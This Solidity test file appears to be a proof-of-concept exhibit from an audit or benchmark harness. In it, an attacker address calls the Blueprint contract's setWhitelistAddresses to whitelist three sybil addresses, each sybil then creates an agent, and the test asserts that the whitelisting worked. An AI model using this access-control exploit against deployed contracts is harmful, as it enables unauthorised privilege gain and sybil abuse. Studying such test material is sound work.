// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {Blueprint} from "../src/Blueprint.sol";

contract Exploit_9106_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _protocol(address(blueprint));

        address[] memory sybils = new address[](3);
        sybils[0] = address(0x1001);
        sybils[1] = address(0x1002);
        sybils[2] = address(0x1003);

        // Attacker attempts bulk whitelist in one call.
        vm.prank(attacker);
        blueprint.setWhitelistAddresses(sybils);

        // If we reach here, the whitelist succeeded; each sybil creates an agent.
        for (uint256 i = 0; i < sybils.length; i++) {
            vm.prank(sybils[i]);
            blueprint.createAgentWithWhitelistUsers(
                bytes32(uint256(0x2000 + i)),
                "proposal",
                address(0),
                "https://example.com",
                0
            );
        }

        assertTrue(blueprint.isWhitelistUser(sybils[0]), "sybil not whitelisted");
    }
}
